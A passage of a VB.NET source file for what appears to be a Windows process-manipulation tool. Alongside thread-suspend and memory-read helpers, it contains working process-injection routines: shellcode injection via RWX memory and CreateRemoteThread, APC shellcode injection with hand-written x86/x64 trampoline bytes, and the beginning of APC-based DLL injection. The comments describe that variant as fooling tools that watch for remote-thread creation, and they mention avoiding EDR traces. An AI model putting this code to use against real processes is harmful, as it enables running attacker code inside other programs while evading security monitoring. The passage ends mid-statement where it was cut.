    ' 0xC0000005 ACCESS_VIOLATION, etc.).  These helpers reinterpret the
    ' bits without bounds-checking, which is what we want when the field
    ' is genuinely unsigned.
    Private Function ReadU64Bits(p As IntPtr, offset As Integer) As ULong
        Return BitConverter.ToUInt64(BitConverter.GetBytes(Marshal.ReadInt64(p, offset)), 0)
    End Function

    Private Function ReadU32Bits(p As IntPtr, offset As Integer) As UInteger
        Return CUInt(Marshal.ReadInt32(p, offset) And &HFFFFFFFFL)
    End Function

    Private Function ReadU16Bits(p As IntPtr, offset As Integer) As UShort
        Return CUShort(Marshal.ReadInt16(p, offset) And &HFFFF)
    End Function

    ' Toolhelp32 snapshot of every TID belonging to processId.  Cheap enough
    ' to call on every debugger stop — the debugger form uses this to build
    ' a clickable thread list without pulling in HandleEnumerator.
    Public Function ListThreadIds(processId As Integer) As List(Of UInteger)
        Dim result As New List(Of UInteger)
        Dim snap As IntPtr = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0UI)
        If snap = New IntPtr(-1) Then Return result
        Try
            Dim te As New THREADENTRY32()
            te.dwSize = CUInt(Marshal.SizeOf(te))
            If Thread32First(snap, te) Then
                Do
                    If te.th32OwnerProcessID = CUInt(processId) Then
                        result.Add(te.th32ThreadID)
                    End If
                Loop While Thread32Next(snap, te)
            End If
        Finally
            CloseHandle(snap)
        End Try
        Return result
    End Function

    Public Function SuspendThreadById(tid As UInteger) As String
        Dim hThread As IntPtr = OpenThread(THREAD_SUSPEND_RESUME, False, tid)
        If hThread = IntPtr.Zero Then Return $"OpenThread failed (err {Marshal.GetLastWin32Error()})"
        Try
            If SuspendThread(hThread) = UInteger.MaxValue Then Return $"SuspendThread failed (err {Marshal.GetLastWin32Error()})"
            Return ""
        Finally
            CloseHandle(hThread)
        End Try
    End Function

    Public Function ResumeThreadById(tid As UInteger) As String
        Dim hThread As IntPtr = OpenThread(THREAD_SUSPEND_RESUME, False, tid)
        If hThread = IntPtr.Zero Then Return $"OpenThread failed (err {Marshal.GetLastWin32Error()})"
        Try
            If ResumeThread(hThread) = UInteger.MaxValue Then Return $"ResumeThread failed (err {Marshal.GetLastWin32Error()})"
            Return ""
        Finally
            CloseHandle(hThread)
        End Try
    End Function

    Public Function TerminateThreadById(tid As UInteger) As String
        Dim hThread As IntPtr = OpenThread(THREAD_TERMINATE, False, tid)
        If hThread = IntPtr.Zero Then Return $"OpenThread failed (err {Marshal.GetLastWin32Error()})"
        Try
            If Not TerminateThread(hThread, 0UI) Then Return $"TerminateThread failed (err {Marshal.GetLastWin32Error()})"
            Return ""
        Finally
            CloseHandle(hThread)
        End Try
    End Function

    Public Function ChangeMemoryProtection(processId As Integer,
                                            baseAddressHex As String,
                                            regionSizeBytes As Long,
                                            newProtect As UInteger) As String
        Dim baseAddr As Long = 0
        If Not Long.TryParse(baseAddressHex.TrimStart("0"c).TrimStart("x"c, "X"c),
                             Globalization.NumberStyles.HexNumber, Nothing, baseAddr) Then
            Return $"Could not parse base address: {baseAddressHex}"
        End If
        Dim hProcess = OpenProcess(PROCESS_VM_OPERATION, False, CUInt(processId))
        If hProcess = IntPtr.Zero Then Return $"OpenProcess failed (err {Marshal.GetLastWin32Error()})"
        Try
            Dim oldProtect As UInteger = 0

            ' Fast path: try the whole region in one call (works for PRV regions and
            ' small MAP regions that don't span internal section boundaries).
            If VirtualProtectEx(hProcess, New IntPtr(baseAddr), CUInt(regionSizeBytes), newProtect, oldProtect) Then
                Return ""
            End If

            ' ERROR_INVALID_PARAMETER (87) on MAP/IMG regions means the range crosses an
            ' internal section boundary that VirtualProtectEx won't span in one call.
            ' Fall back to page-by-page so each call stays within one section.
            Dim bulkErr = Marshal.GetLastWin32Error()
            If bulkErr <> 87 Then
                Return $"VirtualProtectEx failed (err {bulkErr})"
            End If

            Dim succeeded As Long = 0
            Dim failed As Long = 0
            Dim offset As Long = 0
            Do While offset < regionSizeBytes
                Dim pageSize As UInteger = CUInt(Math.Min(&H1000L, regionSizeBytes - offset))
                Dim pageAddr = New IntPtr(baseAddr + offset)
                Dim pageOld As UInteger = 0
                Dim protect = newProtect

                If Not VirtualProtectEx(hProcess, pageAddr, pageSize, protect, pageOld) Then
                    ' ERROR_ACCESS_DENIED (5) on a file-backed MAP region means the mapping
                    ' was opened read-only.  PAGE_WRITECOPY creates a private copy-on-write
                    ' page backed by the pagefile instead of the original file.
                    If Marshal.GetLastWin32Error() = 5 Then
                        protect = ToWriteCopyProtect(newProtect)
                        If protect <> newProtect AndAlso
                           VirtualProtectEx(hProcess, pageAddr, pageSize, protect, pageOld) Then
                            succeeded += 1
                            offset += pageSize
                            Continue Do
                        End If
                    End If
                    failed += 1
                Else
                    succeeded += 1
                End If

                offset += pageSize
            Loop

            If failed = 0 Then Return ""
            Dim total = succeeded + failed
            Return $"{succeeded}/{total} pages changed; {failed} page(s) could not be changed"
        Finally
            CloseHandle(hProcess)
        End Try
    End Function

    ' Maps a writable PAGE_* flag to its WRITECOPY equivalent for file-backed MAP regions.
    ' Returns the original flag unchanged if no WRITECOPY equivalent exists.
    Private Function ToWriteCopyProtect(protect As UInteger) As UInteger
        Select Case protect
            Case PAGE_READWRITE : Return PAGE_WRITECOPY
            Case PAGE_EXECUTE_READWRITE : Return PAGE_EXECUTE_WRITECOPY
            Case Else : Return protect
        End Select
    End Function

    Public Function ReadMemoryRegion(processId As Integer,
                                      baseAddressHex As String,
                                      regionSizeBytes As Long) As (Data As Byte(), ErrorMessage As String)
        Dim baseAddr As Long = 0
        If Not Long.TryParse(baseAddressHex.TrimStart("0"c).TrimStart("x"c, "X"c),
                             Globalization.NumberStyles.HexNumber, Nothing, baseAddr) Then
            Return (Nothing, $"Could not parse base address: {baseAddressHex}")
        End If
        Dim clampedSize = CInt(Math.Min(regionSizeBytes, 64 * 1024 * 1024L))  ' cap at 64 MB
        ' VirtualQueryEx also needs QUERY_LIMITED_INFORMATION to describe the region
        ' before we attempt to read it. Querying first lets us turn ERROR_NOACCESS
        ' (998) and ERROR_PARTIAL_COPY (299) into a specific, correct explanation
        ' instead of a cryptic RPM failure — a hook target that lives in a page
        ' marked PAGE_NOACCESS / PAGE_GUARD, or a window that straddles two
        ' differently-protected regions, is a legitimate observation worth naming.
        Dim hProcess = OpenProcess(PROCESS_VM_READ Or PROCESS_QUERY_LIMITED_INFORMATION,
                                   False, CUInt(processId))
        If hProcess = IntPtr.Zero Then Return (Nothing, $"OpenProcess failed (err {Marshal.GetLastWin32Error()})")
        Try
            ' Probe the region first. If the page at baseAddr isn't committed or
            ' isn't readable, RPM would just fail with 998/299 and we'd have no
            ' idea why. VirtualQueryEx tells us precisely.
            ' Use the IntPtr-sized alias — the legacy VirtualQueryEx uses Integer
            ' for dwLength / return (both SIZE_T natively), which doesn't corrupt
            ' memory for by-value params but is wrong for the return.
            Dim mbi As MEMORY_BASIC_INFORMATION = Nothing
            Dim mbiSize As IntPtr = New IntPtr(Marshal.SizeOf(GetType(MEMORY_BASIC_INFORMATION)))
            Dim qRet As IntPtr = VirtualQueryExSized(hProcess, New IntPtr(baseAddr), mbi, mbiSize)
            If qRet = IntPtr.Zero Then
                Return (Nothing, $"VirtualQueryEx failed at 0x{baseAddr:X} (err {Marshal.GetLastWin32Error()}) — address is likely outside the user-mode address space.")
            End If

            If mbi.State <> MEM_COMMIT Then
                Dim stateName As String = If(mbi.State = &H2000UI, "MEM_RESERVE", If(mbi.State = &H10000UI, "MEM_FREE", $"0x{mbi.State:X}"))
                Return (Nothing, $"Address 0x{baseAddr:X} is not committed memory (State={stateName}) — nothing to read here.")
            End If
            Dim prot As UInteger = mbi.Protect
            If (prot And PAGE_GUARD) <> 0UI Then
                Return (Nothing, $"Address 0x{baseAddr:X} is on a PAGE_GUARD page (Protect=0x{prot:X}) — reading it would trigger a guard violation in the target.")
            End If
            If prot = PAGE_NOACCESS Then
                Return (Nothing, $"Address 0x{baseAddr:X} is PAGE_NOACCESS — the owning process has marked these bytes unreadable (often an obfuscation / anti-analysis measure around a hook trampoline).")
            End If

            ' Shrink the read to the end of THIS region so the call can't straddle
            ' into a sibling page with incompatible protection (which is exactly
            ' what produces ERROR_PARTIAL_COPY mid-sweep).  mbi.RegionSize is the
            ' size from mbi.BaseAddress; what remains from baseAddr is that minus
            ' the offset into the region.
            Dim regionEnd As Long = mbi.BaseAddress.ToInt64() + mbi.RegionSize.ToInt64()
            Dim remainingInRegion As Long = regionEnd - baseAddr
            If remainingInRegion <= 0 Then
                ' Shouldn't happen when VirtualQueryEx succeeds for baseAddr, but
                ' guard it anyway so a weird MBI can't produce a 0-length buf.
                Return (Nothing, $"VirtualQueryEx returned a region that does not contain 0x{baseAddr:X}.")
            End If
            Dim readSize As Integer = CInt(Math.Min(CLng(clampedSize), remainingInRegion))

            Dim buf(readSize - 1) As Byte
            ' Use the IntPtr-sized RPM alias so that `bytesRead` is a true SIZE_T
            ' slot (8 bytes on x64).  The legacy `ByRef Integer` version lets the
            ' native kernel write 8 bytes to a 4-byte managed slot, trampling the
            ' adjacent stack and eventually crashing the CLR.
            Dim bytesReadNative As IntPtr = IntPtr.Zero
            Dim ok As Boolean = ReadProcessMemorySized(hProcess, New IntPtr(baseAddr), buf,
                                                       New IntPtr(readSize), bytesReadNative)
            Dim bytesRead As Integer = CInt(Math.Min(CLng(readSize), bytesReadNative.ToInt64()))
            ' A partial copy (ERROR_PARTIAL_COPY) returns False but still fills the
            ' first `bytesRead` bytes — can still happen if a page inside this
            ' region was decommitted between the query and the read. Partial data
            ' is fully usable for disassembly/hex, so only treat a truly empty
            ' read as failure.
            If Not ok AndAlso bytesRead <= 0 Then
                Return (Nothing, $"ReadProcessMemory failed at 0x{baseAddr:X} (err {Marshal.GetLastWin32Error()}, Protect=0x{prot:X}).")
            End If
            If bytesRead < readSize Then
                Dim trimmed(bytesRead - 1) As Byte
                Buffer.BlockCopy(buf, 0, trimmed, 0, bytesRead)
                Return (trimmed, "")
            End If
            Return (buf, "")
        Finally
            CloseHandle(hProcess)
        End Try
    End Function

    ' =========================================================================
    ' Shellcode injection (#1) — RWX alloc + CreateRemoteThread
    ' =========================================================================
    Public Function InjectShellcode(processId As Integer,
                                     shellcode() As Byte,
                                     Optional debugAction As Action(Of String) = Nothing) As InjectionResult
        If shellcode Is Nothing OrElse shellcode.Length = 0 Then
            Return InjectionResult.Fail("Shellcode is null or empty.")
        End If

        Dim access As UInteger =
            PROCESS_CREATE_THREAD Or PROCESS_QUERY_LIMITED_INFORMATION Or
            PROCESS_VM_OPERATION Or PROCESS_VM_WRITE Or PROCESS_VM_READ
        Dim hProcess As IntPtr = OpenProcess(access, False, CUInt(processId))
        If hProcess = IntPtr.Zero Then
            Return InjectionResult.Fail("OpenProcess failed.", Marshal.GetLastWin32Error())
        End If

        Dim remoteAddr As IntPtr = IntPtr.Zero
        Dim hThread As IntPtr = IntPtr.Zero
        Try
            remoteAddr = AllocRemoteExecutableMemory(hProcess, CUInt(shellcode.Length))
            If remoteAddr = IntPtr.Zero Then
                Return InjectionResult.Fail("VirtualAllocEx (RWX) failed.", Marshal.GetLastWin32Error())
            End If

            Dim written As UInteger = 0
            If Not WriteProcessMemory(hProcess, remoteAddr, shellcode, CUInt(shellcode.Length), written) Then
                Dim wpmErr As Integer = Marshal.GetLastWin32Error()
                ' Free the RWX allocation so a failed inject doesn't leave orphaned
                ' MEM_PRIVATE PAGE_EXECUTE_READWRITE pages sitting in the target —
                ' those show up in EDR scans and outlive us if we don't clean up.
                VirtualFreeEx(hProcess, remoteAddr, 0UI, MEM_RELEASE)
                remoteAddr = IntPtr.Zero
                Return InjectionResult.Fail("WriteProcessMemory failed.", wpmErr)
            End If
            AppUtils.DebugLog("Shellcode", $"({shellcode.Length} bytes) @ 0x{remoteAddr.ToInt64():X}", debugAction)

            Dim tid As UInteger = 0
            hThread = CreateRemoteThread(hProcess, IntPtr.Zero, 0UI, remoteAddr, IntPtr.Zero, 0UI, tid)
            If hThread = IntPtr.Zero Then
                Dim crtErr As Integer = Marshal.GetLastWin32Error()
                VirtualFreeEx(hProcess, remoteAddr, 0UI, MEM_RELEASE)
                remoteAddr = IntPtr.Zero
                Return InjectionResult.Fail("CreateRemoteThread failed.", crtErr)
            End If
            AppUtils.DebugLog("Shellcode", $"thread TID = {tid}", debugAction)

            Return New InjectionResult With {
                .Succeeded = True,
                .Message = $"Shellcode injected at 0x{remoteAddr.ToInt64():X}. TID: {tid}"
            }
        Finally
            If hThread <> IntPtr.Zero Then CloseHandle(hThread)
            CloseHandle(hProcess)
        End Try
    End Function

    ' =========================================================================
    ' APC injection (#9)
    ' =========================================================================
    ' Queues shellcode as a user-mode APC to every alertable thread in the
    ' target process (or a specific thread if targetThreadId != 0).
    ' The shellcode runs the next time each thread calls an alertable wait
    ' (SleepEx, WaitForSingleObjectEx, etc.).
    Public Function ApcInject(processId As Integer,
                               shellcode() As Byte,
                               Optional targetThreadId As UInteger = 0,
                               Optional includeThreadPoolWorkers As Boolean = False,
                               Optional debugAction As Action(Of String) = Nothing) As InjectionResult
        If shellcode Is Nothing OrElse shellcode.Length = 0 Then
            Return InjectionResult.Fail("Shellcode is null or empty.")
        End If

        ' Sanity-warn if the caller-supplied shellcode obviously can't match the
        ' target's bitness — an x64 blob queued to a WOW64 thread faults the moment
        ' the thread wakes, and vice versa.  Non-fatal (we can't inspect arbitrary
        ' shellcode) but the log line saves a lot of head-scratching downstream.
        Dim targetIs32 As Boolean = IsRemoteProcess32Bit(processId)
        If targetIs32 <> Not IsCurrentProcess64Bit() Then
            AppUtils.DebugLog(
                $"ApcInject: target is {(If(targetIs32, "32-bit (WOW64)", "64-bit"))} but host is " &
                $"{(If(IsCurrentProcess64Bit(), "64-bit", "32-bit"))} — make sure the shellcode " &
                $"is assembled for the TARGET arch, not the host.", debugAction)
        End If

        Dim access As UInteger =
            PROCESS_QUERY_LIMITED_INFORMATION Or PROCESS_VM_OPERATION Or
            PROCESS_VM_WRITE Or PROCESS_VM_READ
        Dim hProcess As IntPtr = OpenProcess(access, False, CUInt(processId))
        If hProcess = IntPtr.Zero Then
            Return InjectionResult.Fail("OpenProcess failed.", Marshal.GetLastWin32Error())
        End If

        ' Lifted out of Try so the Finally can free the RWX region when we bail
        ' before any APC gets queued.  bufferHandedOff flips to True only once at
        ' least one QueueUserAPC has succeeded — after that the shellcode buffer
        ' MUST stay live because the queued APC will eventually run against it.
        ' Wrap the caller's shellcode in a one-shot guard trampoline before it
        ' ever hits the target.  We queue this APC to every thread in the
        ' process, so on a well-populated target several threads can enter
        ' alertable waits within milliseconds of each other and all execute
        ' the same buffer concurrently.  Most demo/utility payloads (spawn a
        ' dialog, launch calc, etc.) are one-shots that misbehave under
        ' re-entry — the second run pops another modal MessageBox on a
        ' non-UI thread-pool worker, blocks that thread inside user32's
        ' internal message loop, and by the time the third APC fires the
        ' target's internal alertable wait sites are returning
        ' WAIT_IO_COMPLETION to code that never anticipated it.  The
        ' trampoline atomically claims execution with `lock cmpxchg` on a
        ' single guard byte trailing the payload: the first APC to reach it
        ' runs the shellcode; every subsequent APC finds the flag flipped
        ' and returns immediately.
        Dim payload() As Byte = BuildOneShotApcTrampoline(shellcode, targetIs32)

        Dim remoteAddr As IntPtr = IntPtr.Zero
        Dim bufferHandedOff As Boolean = False
        Try
            remoteAddr = AllocRemoteExecutableMemory(hProcess, CUInt(payload.Length))
            If remoteAddr = IntPtr.Zero Then
                Return InjectionResult.Fail("VirtualAllocEx (RWX) failed.", Marshal.GetLastWin32Error())
            End If

            ' A WoW64 target's x64 heap can legitimately hand back addresses
            ' above 4 GB.  QueueUserAPC on a WoW64 thread uses the address as
            ' a 32-bit EIP when the thread enters alertable wait, so a high
            ' VA gets truncated to garbage and the target's thread jumps into
            ' whatever happens to live at that low VA — a silent, exotic
            ' crash.  Fail loud instead.  In practice VirtualAllocEx almost
            ' always lands low on WoW64 targets, so this is defense in depth.
            If targetIs32 AndAlso CULng(remoteAddr.ToInt64()) > &HFFFFFFFFUL Then
                Return InjectionResult.Fail(
                    $"Allocated shellcode buffer at 0x{remoteAddr.ToInt64():X} is above 4 GB; unusable as a WoW64 APC target (kernel would truncate to a 32-bit EIP).")
            End If

            Dim written As UInteger = 0
            If Not WriteProcessMemory(hProcess, remoteAddr, payload, CUInt(payload.Length), written) Then
                Return InjectionResult.Fail("WriteProcessMemory failed.", Marshal.GetLastWin32Error())
            End If
            AppUtils.DebugLog("APC",
                $"payload ({payload.Length} bytes = {payload.Length - shellcode.Length}-byte one-shot guard + {shellcode.Length}-byte shellcode) @ 0x{remoteAddr.ToInt64():X}",
                debugAction)

            Dim skippedNtdllTids As Integer = 0
            Dim threadIds As List(Of UInteger) = EnumerateApcCandidateThreads(
                processId, hProcess, targetThreadId, includeThreadPoolWorkers,
                debugAction, "APC", skippedNtdllTids)

            If threadIds.Count = 0 Then
                Return InjectionResult.Fail(
                    If(skippedNtdllTids > 0,
                       $"All {skippedNtdllTids} thread(s) in target are ntdll-hosted (thread-pool workers). Pass includeThreadPoolWorkers:=True to queue anyway — expect target instability.",
                       "No threads found in target process."))
            End If

            Dim queued As Integer = 0
            For Each tid In threadIds
                Dim hThread As IntPtr = OpenThread(THREAD_SET_CONTEXT, False, tid)
                If hThread <> IntPtr.Zero Then
                    If QueueUserAPC(remoteAddr, hThread, UIntPtr.Zero) <> 0 Then
                        queued += 1
                        AppUtils.DebugLog("APC", $"queued to TID {tid}", debugAction)
                    End If
                    CloseHandle(hThread)
                End If
            Next

            bufferHandedOff = queued > 0
            Return New InjectionResult With {
                .Succeeded = queued > 0,
                .Message = If(queued > 0,
                              $"APC queued to {queued}/{threadIds.Count} thread(s). Will execute when thread enters alertable wait.",
                              "QueueUserAPC succeeded on 0 threads — target may have no alertable threads.")
            }
        Finally
            ' Free the RWX region if it's still ours — i.e., we allocated but
            ' never handed it off to a queued APC.  Skipping this leaked a
            ' committed executable page containing our shellcode into the
            ' target process on every "no threads" / "0 queued" outcome.
            If remoteAddr <> IntPtr.Zero AndAlso Not bufferHandedOff Then
                VirtualFreeEx(hProcess, remoteAddr, 0UI, MEM_RELEASE)
            End If
            CloseHandle(hProcess)
        End Try
    End Function

    ' Prepends a one-shot guard trampoline to `payload` and appends a single
    ' guard byte, so only the first APC to reach the buffer executes the real
    ' shellcode; every subsequent APC delivered to another thread finds the
    ' flag flipped and returns immediately.  See ApcInject for the "why".
    '
    ' Both variants leave the payload's internal RIP-relative addressing
    ' unchanged: only a fixed prefix is added before the shellcode and one
    ' byte after, so `lea rN, [rel string]` inside the payload still resolves
    ' to the same in-buffer string, just at a higher absolute address.
    Private Function BuildOneShotApcTrampoline(payload() As Byte, targetIs32 As Boolean) As Byte()
        If targetIs32 Then
            ' x86 layout (24 + N bytes total).  ecx = &prefix[5] via
            ' call/pop, then guard = ecx + (18 + N).  Returns with `ret 4`
            ' to satisfy the __stdcall PAPCFUNC convention.
            '
            '   00  E8 00 00 00 00           call $+5
            '   05  59                       pop  ecx                ; ecx = 5
            '   06  B2 01                    mov  dl, 1
            '   08  31 C0                    xor  eax, eax           ; AL = expected 0
            '   0A  F0 0F B0 91 dd dd dd dd  lock cmpxchg [ecx+d32], dl
            '   12  74 03                    je   payload (skip ret 4)
            '   14  C2 04 00                 ret  4                  ; loser exits cleanly
            '   17  ..payload..
            '   17+N 00                      guard byte
            Dim n As Integer = payload.Length
            Dim disp32 As Integer = 18 + n
            Dim wrapper(23 + n) As Byte
            wrapper(0) = &HE8
            wrapper(1) = 0
            wrapper(2) = 0
            wrapper(3) = 0
            wrapper(4) = 0
            wrapper(5) = &H59
            wrapper(6) = &HB2
            wrapper(7) = &H1
            wrapper(8) = &H31
            wrapper(9) = &HC0
            wrapper(10) = &HF0
            wrapper(11) = &HF
            wrapper(12) = &HB0
            wrapper(13) = &H91
            wrapper(14) = CByte(disp32 And &HFF)
            wrapper(15) = CByte((disp32 >> 8) And &HFF)
            wrapper(16) = CByte((disp32 >> 16) And &HFF)
            wrapper(17) = CByte((disp32 >> 24) And &HFF)
            wrapper(18) = &H74
            wrapper(19) = &H3
            wrapper(20) = &HC2
            wrapper(21) = &H4
            wrapper(22) = &H0
            Array.Copy(payload, 0, wrapper, 23, n)
            ' wrapper(23 + n) is the guard byte, zero-initialised by CLR.
            Return wrapper
        Else
            ' x64 layout (18 + N bytes total).  RIP-relative addressing makes
            ' the guard trivially reachable: cmpxchg's disp32 is measured from
            ' the byte after the instruction (offset 12), so d32 = 5 + N.
            '
            '   00  31 C0                    xor  eax, eax           ; AL = expected 0
            '   02  B2 01                    mov  dl, 1
            '   04  F0 0F B0 15 dd dd dd dd  lock cmpxchg [rip+d32], dl
            '   0C  74 03                    je   payload (skip xor+ret)
            '   0E  31 C0                    xor  eax, eax
            '   10  C3                       ret                     ; loser exits cleanly
            '   11  ..payload..
            '   11+N 00                      guard byte
            Dim n As Integer = payload.Length
            Dim disp32 As Integer = 5 + n
            Dim wrapper(17 + n) As Byte
            wrapper(0) = &H31
            wrapper(1) = &HC0
            wrapper(2) = &HB2
            wrapper(3) = &H1
            wrapper(4) = &HF0
            wrapper(5) = &HF
            wrapper(6) = &HB0
            wrapper(7) = &H15
            wrapper(8) = CByte(disp32 And &HFF)
            wrapper(9) = CByte((disp32 >> 8) And &HFF)
            wrapper(10) = CByte((disp32 >> 16) And &HFF)
            wrapper(11) = CByte((disp32 >> 24) And &HFF)
            wrapper(12) = &H74
            wrapper(13) = &H3
            wrapper(14) = &H31
            wrapper(15) = &HC0
            wrapper(16) = &HC3
            Array.Copy(payload, 0, wrapper, 17, n)
            ' wrapper(17 + n) is the guard byte, zero-initialised by CLR.
            Return wrapper
        End If
    End Function

    ' Shared thread-candidate enumeration used by ApcInject (shellcode) and
    ' InjectDllViaApc (LoadLibraryW).  Both variants queue APCs to app-code
    ' threads and need to keep ntdll-hosted thread-pool workers out of the
    ' delivery set — a TppWorker that receives an APC still perturbs its
    ' post-wait state machine even when the APC target is a well-behaved
    ' function like LoadLibraryW, and the target eventually AVs inside
    ' ntdll's wait-return path (fault offset 0x41ED9 on 26100.9444).
    '
    ' In:  processId, hProcess (for the module snapshot; may be
    '      PROCESS_QUERY_LIMITED_INFORMATION or the injector's own handle),
    '      targetThreadId (0 = enumerate, non-zero = single-shot),
    '      includeThreadPoolWorkers (True to broadcast to every thread —
    '      caller opt-in for exotic targets with no other alertable
    '      threads), debugAction, logTag ("APC" / "APC DLL").
    ' Out: list of TIDs to queue APCs to.  Empty means either "no threads"
    '      or "every thread was ntdll-hosted and the caller didn't opt in."
    ' ByRef skippedNtdllTids: how many threads the filter refused.  Callers
    ' use this to craft the "opt in to broadcast anyway" error message when
    ' the list comes back empty.
    Private Function EnumerateApcCandidateThreads(processId As Integer,
                                                  hProcess As IntPtr,
                                                  targetThreadId As UInteger,
                                                  includeThreadPoolWorkers As Boolean,
                                                  debugAction As Action(Of String),
                                                  logTag As String,
                                                  ByRef skippedNtdllTids As Integer) As List(Of UInteger)
        Dim threadIds As New List(Of UInteger)
        skippedNtdllTids = 0
        If targetThreadId <> 0 Then
            threadIds.Add(targetThreadId)
            Return threadIds
        End If

        Dim queriesAttempted As Integer = 0
        Dim queriesSucceeded As Integer = 0
        Dim ntdllLo As Long = 0
        Dim ntdllHi As Long = 0
        If Not includeThreadPoolWorkers Then
            Try
                For Each m In ProcessModuleSnapshot.Enumerate(processId, hProcess)
                    If String.Equals(m.Name, "ntdll.dll", StringComparison.OrdinalIgnoreCase) Then
                        ntdllLo = m.BaseAddress.ToInt64()
                        ntdllHi = ntdllLo + CLng(m.Size)
                        Exit For
                    End If
                Next
            Catch ex As Exception
                AppUtils.DebugLog(logTag,
                    $"ntdll range lookup failed ({ex.Message}); falling back to no filter.",
                    debugAction)
            End Try
        End If
        Dim canFilter As Boolean = ntdllHi > ntdllLo
        Dim addrBuf As IntPtr = If(canFilter, Marshal.AllocHGlobal(IntPtr.Size), IntPtr.Zero)
        Try
            Dim snap As IntPtr = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0UI)
            If snap <> New IntPtr(-1) Then
                Try
                    Dim te As New THREADENTRY32()
                    te.dwSize = CUInt(Marshal.SizeOf(te))
                    If Thread32First(snap, te) Then
                        Do
                            If te.th32OwnerProcessID = CUInt(processId) Then
                                Dim keep As Boolean = True
                                If canFilter Then
                                    ' ThreadQuerySetWin32StartAddress (info class 9) needs
                                    ' THREAD_QUERY_INFORMATION.  THREAD_QUERY_LIMITED
                                    ' returns STATUS_INFO_LENGTH_MISMATCH here on Win11 —
                                    ' fall back to LIMITED only for hardened targets that
                                    ' refuse the wider mask, so we at least get a handle.
                                    Dim hT As IntPtr = OpenThread(THREAD_QUERY_INFORMATION, False, te.th32ThreadID)
                                    If hT = IntPtr.Zero Then
                                        hT = OpenThread(THREAD_QUERY_LIMITED_INFORMATION, False, te.th32ThreadID)
                                    End If
                                    If hT <> IntPtr.Zero Then
                                        queriesAttempted += 1
                                        Try
                                            Dim ret As UInteger = 0
                                            Dim st As Integer = NtQueryInformationThread(
                                                hT, ThreadQuerySetWin32StartAddress,
                                                addrBuf, CUInt(IntPtr.Size), ret)
                                            If st = 0 Then
                                                queriesSucceeded += 1
                                                Dim startVa As Long =
                                                    If(IntPtr.Size = 8,
                                                       Marshal.ReadInt64(addrBuf),
                                                       CLng(Marshal.ReadInt32(addrBuf)) And &HFFFFFFFFL)
                                                If startVa >= ntdllLo AndAlso startVa < ntdllHi Then
                                                    keep = False
                                                    skippedNtdllTids += 1
                                                End If
                                            End If
                                        Finally
                                            CloseHandle(hT)
                                        End Try
                                    End If
                                End If
                                If keep Then threadIds.Add(te.th32ThreadID)
                            End If
                        Loop While Thread32Next(snap, te)
                    End If
                Finally
                    CloseHandle(snap)
                End Try
            End If
        Finally
            If addrBuf <> IntPtr.Zero Then Marshal.FreeHGlobal(addrBuf)
        End Try
        If canFilter Then
            AppUtils.DebugLog(logTag,
                $"NtQueryInformationThread succeeded on {queriesSucceeded}/{queriesAttempted} thread(s); filtered {skippedNtdllTids} ntdll-hosted; {threadIds.Count} candidate(s) remain.",
                debugAction)
            ' Hardened target refused most queries: collapse to the lowest TID
            ' to keep blast radius at 1.  Toolhelp32 enumeration order isn't
            ' guaranteed, but Windows assigns TIDs monotonically at CreateThread
            ' time, so the lowest surviving TID is usually the primary thread
            ' or an early worker — less likely to be a late-spawned TppWorker.
            If queriesAttempted > 0 _
               AndAlso queriesSucceeded * 2 < queriesAttempted _
               AndAlso threadIds.Count > 1 Then
                Dim primaryTid As UInteger = threadIds(0)
                For Each t In threadIds
                    If t < primaryTid Then primaryTid = t
                Next
                AppUtils.DebugLog(logTag,
                    $"filter unreliable (majority of NtQueryInformationThread calls failed); collapsing to lowest TID {primaryTid} only to keep blast radius at 1.",
                    debugAction)
                threadIds.Clear()
                threadIds.Add(primaryTid)
            End If
        End If
        Return threadIds
    End Function

    ' =========================================================================
    ' APC injection — DLL variant
    ' =========================================================================
    ' Same shape as the shellcode ApcInject, but the "payload" is just a
    ' UTF-16 DLL path and the APC pointer we queue is LoadLibraryW in the
    ' target's kernel32.  When an alertable thread wakes, it calls
    ' LoadLibraryW(pathBuffer) and DllMain runs inside the target.
    '
    ' Advantages over CreateRemoteThread-at-LoadLibraryW:
    '   • No new thread appears in the target — the load happens on an
    '     existing thread's next alertable wait.  Fools tools that only
    '     watch for anomalous CreateRemoteThread activity.
    '   • Works on some sandbox / mitigated targets that block
    '     CreateRemoteThread but leave QueueUserAPC available.
    '
    ' Caveats:
    '   • Runs only when the target thread enters an alertable wait
    '     (SleepEx / WaitForSingleObjectEx / etc.).  A busy CPU-bound
    '     thread will never fire the APC.  Queueing to every thread in
    '     the process maximises the chance one of them alertable-waits.
    '   • The path buffer is allocated RW (no execute), so this method
    '     doesn't create any RWX region.  Freed on failure.
    Public Function InjectDllViaApc(processId As Integer,
                                     dllPath As String,
                                     Optional targetThreadId As UInteger = 0,
                                     Optional includeThreadPoolWorkers As Boolean = False,
                                     Optional debugAction As Action(Of String) = Nothing) As InjectionResult
        If String.IsNullOrWhiteSpace(dllPath) Then Return InjectionResult.Fail("DLL path is null or empty.")
        If Not IO.File.Exists(dllPath) Then Return InjectionResult.Fail($"DLL not found on disk: ""{dllPath}""")

        ' Bitness cross-check: mismatched payload would fail inside the
        ' target with LoadLibraryW returning 0 (no way to observe from
        ' here since the APC runs asynchronously), so bail up front.
        Dim targetIs32 As Boolean = IsRemoteProcess32Bit(processId)
        If Not IsCurrentProcess64Bit() AndAlso Not targetIs32 Then
            Return InjectionResult.Fail("32-bit host cannot inject into a 64-bit target — use the x64 build.")
        End If
        Dim payloadPe = PeInspector.ParsePe(dllPath)
        If payloadPe Is Nothing OrElse Not payloadPe.IsValidPe Then
            Return InjectionResult.Fail($"Invalid PE: {If(payloadPe?.ParseError, "unknown")}")
        End If
        If payloadPe.IsPe32Plus AndAlso targetIs32 Then
            Return InjectionResult.Fail("64-bit DLL cannot be injected into a 32-bit (WOW64) target.")
        End If
        If Not payloadPe.IsPe32Plus AndAlso Not targetIs32 Then
            Return InjectionResult.Fail("32-bit DLL cannot be injected into a 64-bit target.")
        End If

        Dim loadLibraryAddr As IntPtr = GetRemoteFunctionAddress(processId, "kernel32.dll", "LoadLibraryW", debugAction)
        If loadLibraryAddr = IntPtr.Zero Then
            Dim sameBitness As Boolean = IsCurrentProcess64Bit() = Not targetIs32
            If sameBitness Then
                loadLibraryAddr = GetProcAddress(GetModuleHandle("kernel32.dll"), "LoadLibraryW")
            End If
            If loadLibraryAddr = IntPtr.Zero Then
                Return InjectionResult.Fail("Could not resolve LoadLibraryW in kernel32.dll.", Marshal.GetLastWin32Error())
            End If
        End If

        Dim access As UInteger =
